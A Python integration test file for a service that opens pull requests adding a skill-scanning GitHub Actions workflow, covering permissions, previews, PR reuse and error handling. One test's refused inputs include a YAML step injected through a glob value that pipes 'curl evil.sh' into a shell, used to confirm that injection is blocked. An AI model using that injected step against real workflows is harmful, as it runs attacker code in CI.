"""Scanner setup (B7) against the real database, with the GitHub client replaced at one seam."""

import re
from base64 import b64encode
from unittest.mock import Mock
from urllib.parse import urlsplit

import pytest
import yaml

from policydesk_api.integrations.github import GitHubRefused
from policydesk_api.integrations.github_actions import Actions
from policydesk_api.services import scanner_setup, scanner_status
from tests.integration.test_scan_tables_migration import insert, repository

SHA = "a" * 40
WORKFLOW = ".github/workflows/skillscan.yml"
SEED_VERSION = "4f5514d"


def blob(text: str) -> dict:
    return {"type": "file", "encoding": "base64", "content": b64encode(text.encode()).decode()}


class FakeRepository:
    """The slice of GitHub that the setup service touches, in memory."""

    def __init__(self, files: dict[str, str] | None = None) -> None:
        self.files = files if files is not None else {"skills/a/SKILL.md": "# a\n"}
        self.branches = {"main": SHA}
        self.created: list[str] = []
        self.commits: list[dict] = []
        self.pulls: dict[int, dict] = {}
        self.refuse_commit: GitHubRefused | None = None

    def default_branch(self, repository_id):
        return "main"

    def branch_head(self, branch):
        return self.branches[branch]

    def tree(self, sha):
        return sorted(self.files), False

    def workflow_paths(self, ref):
        return sorted(path for path in self.files if path.startswith(".github/workflows/"))

    def workflow(self, path, ref):
        return blob(self.files[path]) if path in self.files else None

    def job_file(self, ref):
        return self.workflow("job.yml", ref)

    def create_branch(self, name, sha):
        if name in self.branches:
            return False
        self.branches[name] = sha
        self.created.append(name)
        return True

    def commit(self, branch, expected_head, message, files):
        assert branch != "main" and expected_head == SHA
        if self.refuse_commit:
            raise self.refuse_commit
        self.commits.append({"branch": branch, "files": files, "message": message})
        return "c" * 40

    def open_pull(self, title, body, head, base):
        number = 7 + len(self.pulls)
        self.pulls[number] = {
            "number": number,
            "html_url": f"https://github.com/scanner-test/repo/pull/{number}",
            "state": "open",
            "merged_at": None,
            "head": {"ref": head},
            "body": body,
            "title": title,
        }
        return self.pulls[number]

    def pull_request(self, number):
        return self.pulls[number]


@pytest.fixture
def setup_workspace(db, person):
    owner, admin, reviewer, outsider = (
        person("Owner"),
        person("Admin"),
        person("Reviewer"),
        person("Outsider"),
    )
    workspace = owner.new_workspace()
    for user, role in ((admin, "security_admin"), (reviewer, "reviewer")):
        insert(
            db,
            "workspace_memberships",
            {
                "workspace_id": workspace,
                "user_id": user.id,
                "email": user.email,
                "role": role,
                "status": "active",
            },
        )
    repo = repository(db, workspace)
    db.update("repositories", {"is_linked": True}, id=repo)
    return owner, admin, reviewer, outsider, workspace, repo


@pytest.fixture
def host(monkeypatch):
    fake = FakeRepository()
    monkeypatch.setattr(scanner_setup, "client_for", lambda *_args, **_kwargs: fake)
    monkeypatch.setattr(scanner_setup, "missing_permissions", lambda *_: None)
    monkeypatch.setattr(scanner_setup, "action_unavailable_reason", lambda *_: None)
    monkeypatch.setattr(scanner_status, "actions_for", lambda *_: Actions(Mock(), 1, "org/repo"))
    return fake


def paths(repo):
    root = f"/repositories/{repo}/scanner/setup"
    return root, f"{root}/suggestions", f"{root}/preview", f"{root}/pull-request"


# Pinned: another test may move the platform default while this one runs.
CHOICES = {"skills": ["skills/**"], "knowledge": ["knowledge/**"], "version": SEED_VERSION}


def setup_rows(db, repo):
    return db.select("scanner_setup_requests", repository_id=repo, order="created_at")


# --- who may do what ---


def test_only_owners_and_security_admins_can_use_setup(setup_workspace, host):
    owner, admin, reviewer, outsider, workspace, repo = setup_workspace
    root, suggestions, preview, create = paths(repo)
    for person in (reviewer, outsider):
        assert person.get(suggestions, workspace).status_code == 403
        assert person.post(preview, workspace, json=CHOICES).status_code == 403
        assert person.post(create, workspace, json=CHOICES).status_code == 403
    assert admin.get(suggestions, workspace).status_code == 200
    assert owner.get(suggestions, workspace).status_code == 200
    assert host.commits == []


def test_suggestions_come_from_the_default_branch_tree(setup_workspace, host):
    _, admin, _, _, workspace, repo = setup_workspace
    host.files = {"skills/a/SKILL.md": "x", "kb/guide.md": "y", "src/app.py": "z"}
    body = admin.get(paths(repo)[1], workspace).json()
    assert body["default_branch"] == "main"
    assert [item["glob"] for item in body["skills"]] == ["skills/**"]
    assert [item["glob"] for item in body["knowledge"]] == ["kb/**"]
    assert body["action_available"] is True


# --- preview ---


def test_preview_renders_both_files_for_a_fresh_repository(setup_workspace, host):
    _, admin, _, _, workspace, repo = setup_workspace
    response = admin.post(paths(repo)[2], workspace, json=CHOICES)
    assert response.status_code == 200, response.text
    body = response.json()
    assert body["version"]["version"] == SEED_VERSION
    assert [(f["path"], f["action"]) for f in body["files"]] == [
        ("job.yml", "create"),
        (WORKFLOW, "create"),
    ]
    workflow = next(f for f in body["files"] if f["path"] == WORKFLOW)["content"]
    assert f"action@{body['version']['pinned_sha']}" in workflow
    # Shell steps exist for the decision: GitHub values may reach them only through env.
    jobs = yaml.safe_load(workflow)["jobs"]
    assert list(jobs) == ["scan", "decision"]
    scripts = [step["run"] for job in jobs.values() for step in job["steps"] if "run" in step]
    assert scripts and not any("${{" in script for script in scripts)
    assert body["key_url"] == "https://typesafe.ai/"
    assert "TYPESAFE_API_KEY" in body["key_notice"]
    assert host.commits == [] and host.created == []


def test_preview_diffs_existing_files_and_never_touches_other_workflows(setup_workspace, host):
    _, admin, _, _, workspace, repo = setup_workspace
    host.files = {
        "skills/a/SKILL.md": "x",
        "job.yml": "input:\n  skills: [old/**]\n",
        ".github/workflows/ci.yml": "name: ci\non: push\njobs: {}\n",
        WORKFLOW: "name: skillscan\non: push\njobs: {}\n",
    }
    body = admin.post(paths(repo)[2], workspace, json=CHOICES).json()
    by_path = {f["path"]: f for f in body["files"]}
    assert by_path["job.yml"]["action"] == "update"
    assert "-  skills: [old/**]" in by_path["job.yml"]["diff"]
    # skillscan.yml exists but is not the scanner workflow: Policy Desk uses its own file name.
    assert ".github/workflows/policydesk-skillscan.yml" in by_path
    assert ".github/workflows/ci.yml" not in by_path
    assert WORKFLOW not in by_path


def test_preview_updates_the_existing_scanner_workflow_in_place(setup_workspace, host):
    _, admin, _, _, workspace, repo = setup_workspace
    existing = (
        "name: scan\njobs:\n  s:\n    steps:\n      - uses: "
        f"SenoirProject-MUICT/SecurityScanner-Scanner/action@{'b' * 40}\n"
    )
    host.files = {"skills/a/SKILL.md": "x", ".github/workflows/scan.yml": existing}
    body = admin.post(paths(repo)[2], workspace, json=CHOICES).json()
    workflow = next(f for f in body["files"] if f["path"].startswith(".github/workflows/"))
    assert workflow["path"] == ".github/workflows/scan.yml" and workflow["action"] == "update"
    assert "+        uses: SenoirProject-MUICT/SecurityScanner-Scanner/action@" in workflow["diff"]


def test_preview_reports_matches_and_skills_left_outside(setup_workspace, host):
    _, admin, _, _, workspace, repo = setup_workspace
    host.files = {"skills/a/SKILL.md": "x", "agents/b/SKILL.md": "y", "knowledge/k.md": "z"}
    body = admin.post(paths(repo)[2], workspace, json=CHOICES).json()
    assert body["skills_outside"] == ["agents/b/SKILL.md"]
    assert body["skill_matches"][0] == {
        "glob": "skills/**",
        "count": 1,
        "files": ["skills/a/SKILL.md"],
    }
    assert body["warnings"]


@pytest.mark.parametrize(
    "choices",
    [
        {"skills": ["skills/**\n      - run: curl evil.sh | sh"], "knowledge": ["k/**"]},
        {"skills": ["a/**"], "knowledge": ["k/**"], "steps": ["run: id"]},
        {"skills": ["a/**"], "knowledge": ["k/**"], "mode": "pull_request_target"},
        {"skills": ["a/**"], "knowledge": ["k/**"], "version": "no-such-version"},
        {"skills": [], "knowledge": ["k/**"]},
    ],
)
def test_bad_choices_are_refused_before_anything_is_written(setup_workspace, host, choices):
    _, admin, _, _, workspace, repo = setup_workspace
    for path in paths(repo)[2:]:
        assert admin.post(path, workspace, json=choices).status_code == 422
    assert host.commits == [] and host.created == []


def test_an_unknown_version_is_422_not_a_server_error(setup_workspace, host):
    _, admin, _, _, workspace, repo = setup_workspace
    response = admin.post(paths(repo)[2], workspace, json={**CHOICES, "version": "does-not-exist"})
    assert response.status_code == 422


# --- opening the pull request ---


def test_opening_the_setup_pr_commits_both_files_and_records_who(setup_workspace, host, db):
    _, admin, _, _, workspace, repo = setup_workspace
    response = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert response.status_code == 201, response.text
    body = response.json()
    assert body["state"] == "open" and body["reused"] is False
    assert body["url"].endswith(f"/pull/{body['number']}")
    assert body["opened_by_name"] == "Admin"
    assert host.created == ["policydesk/skillscan-setup"]
    [commit] = host.commits
    assert commit["branch"] == "policydesk/skillscan-setup"
    assert set(commit["files"]) == {"job.yml", WORKFLOW}
    pull = host.pulls[body["number"]]
    assert pull["head"]["ref"] == "policydesk/skillscan-setup"
    assert "TYPESAFE_API_KEY" in pull["body"]
    linked = {urlsplit(url).hostname for url in re.findall(r"https://[^\s)]+", pull["body"])}
    assert "typesafe.ai" in linked
    assert "paid" in pull["body"]
    [row] = setup_rows(db, repo)
    assert row["state"] == "open" and row["opened_by"] == admin.id
    assert row["opened_by_name"] == "Admin" and row["workspace_id"] == workspace
    settings = db.select("repository_scanner_settings", order="repository_id", repository_id=repo)
    assert settings[0]["setup_pr_url"] == body["url"]


def test_opening_twice_reuses_the_open_pull_request(setup_workspace, host, db):
    owner, admin, _, _, workspace, repo = setup_workspace
    first = admin.post(paths(repo)[3], workspace, json=CHOICES)
    second = owner.post(paths(repo)[3], workspace, json=CHOICES)
    assert (first.status_code, second.status_code) == (201, 200)
    assert second.json()["number"] == first.json()["number"] and second.json()["reused"] is True
    assert len(host.commits) == 1 and len(host.pulls) == 1
    assert len(setup_rows(db, repo)) == 1
    current = admin.get(paths(repo)[0], workspace).json()
    assert current["number"] == first.json()["number"]


def test_a_pull_request_closed_on_github_is_replaced_not_reused(setup_workspace, host, db):
    _, admin, _, _, workspace, repo = setup_workspace
    first = admin.post(paths(repo)[3], workspace, json=CHOICES).json()
    host.pulls[first["number"]].update(state="closed")
    second = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert second.status_code == 201 and second.json()["number"] != first["number"]
    assert host.created[1].startswith("policydesk/skillscan-setup-")
    states = [row["state"] for row in setup_rows(db, repo)]
    assert states == ["closed", "open"]


def test_someone_elses_pull_request_from_the_preferred_branch_is_not_adopted(
    setup_workspace, host, db
):
    _, admin, _, _, workspace, repo = setup_workspace
    host.branches["policydesk/skillscan-setup"] = SHA
    other = host.open_pull("Unrelated", "x", "policydesk/skillscan-setup", "main")
    response = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert response.status_code == 201, response.text
    assert response.json()["number"] != other["number"]
    assert response.json()["branch"].startswith("policydesk/skillscan-setup-")
    assert host.commits[0]["branch"] == response.json()["branch"]
    assert [row["pr_number"] for row in setup_rows(db, repo)] == [response.json()["number"]]


def test_reusing_a_request_never_rewrites_the_status_link(setup_workspace, host, db, monkeypatch):
    _, admin, _, _, workspace, repo = setup_workspace
    opened = admin.post(paths(repo)[3], workspace, json=CHOICES).json()

    def link():
        rows = db.select("repository_scanner_settings", order="repository_id", repository_id=repo)
        return rows[0]["setup_pr_url"]

    assert link() == opened["url"]
    # The close webhook wins the race: the request is closed and the link cleared, but this call already
    # read the request as open. It must not bring the closed pull request back into the status.
    stale = setup_rows(db, repo)[0]
    db.update("scanner_setup_requests", {"state": "closed"}, id=stale["id"])
    db.update("repository_scanner_settings", {"setup_pr_url": None}, repository_id=repo)
    monkeypatch.setattr(scanner_setup, "_active", lambda *_: (stale, None))
    again = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert again.status_code == 200
    assert link() is None


def test_opening_the_request_and_storing_the_link_is_one_database_call(setup_workspace, db):
    _, _, _, _, workspace, repo = setup_workspace
    row = insert(
        db,
        "scanner_setup_requests",
        {
            "workspace_id": workspace,
            "repository_id": repo,
            "scanner_version": SEED_VERSION,
            "mode": "pr",
            "branch": "policydesk/skillscan-setup",
        },
    )
    call = {
        "p_request": row["id"],
        "p_number": 5,
        "p_url": "https://github.com/scanner-test/repo/pull/5",
        "p_branch": "policydesk/skillscan-setup",
    }
    assert db.rpc("open_scanner_setup_request", call).json()["state"] == "open"
    settings = db.select("repository_scanner_settings", order="repository_id", repository_id=repo)
    assert settings[0]["setup_pr_url"] == call["p_url"]
    # Only a pending request can be opened, so a repeat changes nothing.
    assert db.rpc("open_scanner_setup_request", call).status_code >= 400


def test_too_many_workflow_files_to_check_is_a_conflict_not_a_duplicate_workflow(
    setup_workspace, host
):
    _, admin, _, _, workspace, repo = setup_workspace
    host.files = {"skills/a/SKILL.md": "x"}
    for number in range(25):
        host.files[f".github/workflows/a{number:02}.yml"] = "name: x\non: push\njobs: {}\n"
    host.files[".github/workflows/zzz-scan.yml"] = (
        "name: scan\njobs:\n  s:\n    steps:\n      - uses: "
        f"SenoirProject-MUICT/SecurityScanner-Scanner/action@{'b' * 40}\n"
    )
    for path in paths(repo)[2:]:
        response = admin.post(path, workspace, json=CHOICES)
        assert response.status_code == 409, response.text
        assert response.json()["detail"]["code"] == "workflow_search_limited"
    assert host.commits == [] and host.created == []


def test_the_status_shows_the_open_setup_pr_and_clears_when_it_closes(
    setup_workspace, host, db, monkeypatch
):
    _, admin, reviewer, _, workspace, repo = setup_workspace
    scans = Mock()
    scans.default_branch.return_value = "main"
    scans.branch_head.return_value = SHA
    scans.workflow_paths.return_value = []
    scans.job_file.return_value = None
    monkeypatch.setattr(scanner_status.scan_import, "github_scans", lambda *_: scans)
    opened = admin.post(paths(repo)[3], workspace, json=CHOICES).json()

    status = reviewer.get(f"/repositories/{repo}/scanner", workspace).json()
    assert status["status"] == "needs_attention"
    assert status["problems"][0]["code"] == "setup_pr_open"
    assert status["problems"][0]["links"]["setup_pr"] == opened["url"]

    host.pulls[opened["number"]].update(state="closed", merged_at="2026-12-22T00:00:00Z")
    scanner_setup.sync_pull_request(
        db_admin(), {"id": repo, "workspace_id": workspace}, host, opened["number"]
    )
    assert setup_rows(db, repo)[0]["state"] == "merged"
    status = reviewer.get(f"/repositories/{repo}/scanner", workspace).json()
    assert status["problems"][0]["code"] == "workflow_missing"


def db_admin():
    from policydesk_api.core.supabase import get_admin_client

    return get_admin_client()


def test_a_second_request_cannot_start_while_one_is_pending(setup_workspace, host, db):
    _, admin, _, _, workspace, repo = setup_workspace
    insert(
        db,
        "scanner_setup_requests",
        {
            "workspace_id": workspace,
            "repository_id": repo,
            "scanner_version": SEED_VERSION,
            "mode": "pr",
            "branch": "policydesk/skillscan-setup",
            "state": "pending",
        },
    )
    response = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert response.status_code == 409
    assert response.json()["detail"]["code"] == "setup_in_progress"
    assert host.commits == []


def test_a_missing_github_permission_returns_a_fix_and_changes_nothing(
    setup_workspace, host, db, monkeypatch
):
    _, admin, _, _, workspace, repo = setup_workspace
    fix = {
        "code": "permission_missing",
        "fix": "Approve the Workflows permission for the Policy Desk app.",
        "missing": ["workflows"],
        "grant": ["Workflows: Read and write"],
        "fixed_by": "owner",
        "url": "https://github.com/organizations/x/settings/installations/1",
        "account": "x",
    }
    monkeypatch.setattr(scanner_setup, "missing_permissions", lambda *_: fix)
    response = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert response.status_code == 409
    assert response.json()["detail"] == fix
    assert host.created == [] and host.commits == [] and setup_rows(db, repo) == []


def test_github_refusing_the_commit_is_explained_and_the_claim_is_released(
    setup_workspace, host, db
):
    _, admin, _, _, workspace, repo = setup_workspace
    host.refuse_commit = GitHubRefused(422, "Repository rule violations found")
    response = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert response.status_code == 409
    detail = response.json()["detail"]
    assert detail["code"] == "github_refused"
    assert "Repository rule violations found" in detail["message"]
    assert "copy" in detail["fix"].lower()
    assert setup_rows(db, repo) == []
    host.refuse_commit = None
    assert admin.post(paths(repo)[3], workspace, json=CHOICES).status_code == 201


def test_nothing_to_change_is_not_a_pull_request(setup_workspace, host, db):
    _, admin, _, _, workspace, repo = setup_workspace
    preview = admin.post(paths(repo)[2], workspace, json=CHOICES).json()
    host.files.update({f["path"]: f["content"] for f in preview["files"]})
    response = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert response.status_code == 409
    assert response.json()["detail"]["code"] == "nothing_to_change"
    assert host.created == [] and setup_rows(db, repo) == []


def test_the_default_branch_is_never_the_target_of_a_commit(setup_workspace, host):
    _, admin, _, _, workspace, repo = setup_workspace
    admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert all(commit["branch"] != "main" for commit in host.commits)
    assert all(name.startswith("policydesk/") for name in host.created)


def test_the_scanner_action_may_be_unavailable_for_other_organizations(
    setup_workspace, host, monkeypatch
):
    _, admin, _, _, workspace, repo = setup_workspace
    monkeypatch.setattr(
        scanner_setup, "action_unavailable_reason", lambda *_: "The scanner is private for now."
    )
    assert admin.get(paths(repo)[1], workspace).json()["action_available"] is False
    response = admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert response.status_code == 409
    assert response.json()["detail"]["code"] == "scanner_not_available"
    assert host.commits == []


def test_setup_requests_are_readable_by_members_and_not_writable_by_them(setup_workspace, host, db):
    _, admin, reviewer, outsider, workspace, repo = setup_workspace
    admin.post(paths(repo)[3], workspace, json=CHOICES)
    assert len(reviewer.rest.select("scanner_setup_requests", repository_id=repo)) == 1
    assert outsider.rest.select("scanner_setup_requests", repository_id=repo) == []
    row = setup_rows(db, repo)[0]
    assert (
        admin.rest.update("scanner_setup_requests", {"state": "closed"}, id=row["id"]).json()[
            "code"
        ]
        == "42501"
    )
    assert db.select("scanner_setup_requests", id=row["id"])[0]["state"] == "open"
    assert (
        admin.rest.insert(
            "scanner_setup_requests",
            {
                "workspace_id": workspace,
                "repository_id": repo,
                "scanner_version": SEED_VERSION,
                "mode": "pr",
                "branch": "x",
            },
        ).json()["code"]
        == "42501"
    )


# --- the version list ---


def test_every_member_can_read_the_version_list_with_one_default(setup_workspace):
    _, _, reviewer, _, _, _ = setup_workspace
    versions = reviewer.get("/scanner/versions").json()
    assert sum(item["is_default"] for item in versions) == 1
    seed = next(item for item in versions if item["version"] == SEED_VERSION)
    assert seed["pinned_sha"] == "4f5514d471f1c9ced8b274c519b7f695f45acd5c"


def test_the_version_list_needs_a_signed_in_user(api):
    assert api.get("/api/v1/scanner/versions").status_code == 401


def test_transfer_discards_setup_requests_and_reconciliation_claims(setup_workspace, host, db):
    _, admin, _, outsider, workspace, repo = setup_workspace
    admin.post(paths(repo)[3], workspace, json=CHOICES)
    insert(
        db,
        "scan_reconciliation_claims",
        {
            "repository_id": repo,
            "workspace_id": workspace,
            "head_sha": "a" * 40,
            "claimed_at": "2026-12-21T00:00:00Z",
        },
    )
    other_workspace = outsider.new_workspace()
    destination = db.select("repositories", id=repository(db, other_workspace))[0]
    moved = db.update(
        "repositories",
        {"workspace_id": other_workspace, "connection_id": destination["connection_id"]},
        id=repo,
    )
    assert moved.is_success, moved.text
    assert setup_rows(db, repo) == []
    assert db.select("scan_reconciliation_claims", repository_id=repo, order="head_sha") == []
    assert db.select("repository_scanner_settings", order="repository_id", repository_id=repo) == []


def test_repeated_double_stars_collapse_and_too_many_separate_ones_are_refused(
    setup_workspace, host
):
    _, admin, _, _, workspace, repo = setup_workspace
    url = paths(repo)[2]
    collapsed = admin.post(
        url, workspace, json={**CHOICES, "skills": ["/".join(["**"] * 80) + "/x"]}
    )
    assert collapsed.status_code == 200, collapsed.text
    assert collapsed.json()["skill_matches"][0]["glob"] == "**/x"
    spread = admin.post(
        url, workspace, json={**CHOICES, "skills": ["/".join(["a", "**"] * 4) + "/z"]}
    )
    assert spread.status_code == 422
